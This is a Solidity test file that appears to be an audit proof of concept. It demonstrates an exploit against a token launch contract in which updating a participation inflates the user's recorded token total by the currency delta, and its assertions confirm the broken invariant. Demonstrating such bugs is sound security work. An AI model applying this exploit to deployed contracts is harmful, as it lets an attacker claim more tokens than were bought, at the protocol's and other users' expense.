// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_39_L08b1_r2 is ExhibitHarness {
    bytes32 constant GROUP_ID = keccak256("exploitGroup");
    bytes32 constant USER_ID = keccak256("attackerUser");
    bytes32 constant PART_ID_1 = keccak256("part1");
    bytes32 constant PART_ID_2 = keccak256("part2");
    uint256 constant PK = 0xA11CE;
    address attacker;

    function exploit() internal override {
        attacker = vm.addr(PK);
        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));
        _impact("token_decimals", 18);

        // Fund attacker with enough currency for both participation and update.
        vm.prank(user1);
        currency.transfer(attacker, 2000e18);

        _createGroup();
        _participate();
        _update();

        uint256 recorded = launch.getUserTokensByLaunchGroup(GROUP_ID, USER_ID);
        uint256 actual = launch.getParticipationInfo(PART_ID_2).tokenAmount;
        assertEq(actual, 1000e18, "actual token amount");
        assertEq(recorded, 1500e18, "userTokens inflated by currency delta instead of token delta");
        assertGt(recorded, actual, "recorded position exceeds actual tokens");
        _impact("broken_invariant", 1);
    }

    function _createGroup() private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 2e18, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000e18,
            minTokenAmountPerUser: 0,
            maxTokenAmountPerUser: 3000e18,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(GROUP_ID, address(currency), cfg, settings);
    }

    function _participate() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            launchParticipationId: PART_ID_1,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: 500e18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(attacker);
        currency.approve(address(launch), 2000e18);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _update() private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            prevLaunchParticipationId: PART_ID_1,
            newLaunchParticipationId: PART_ID_2,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: 1000e18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(attacker);
        launch.updateParticipation(req, sig);
    }
}
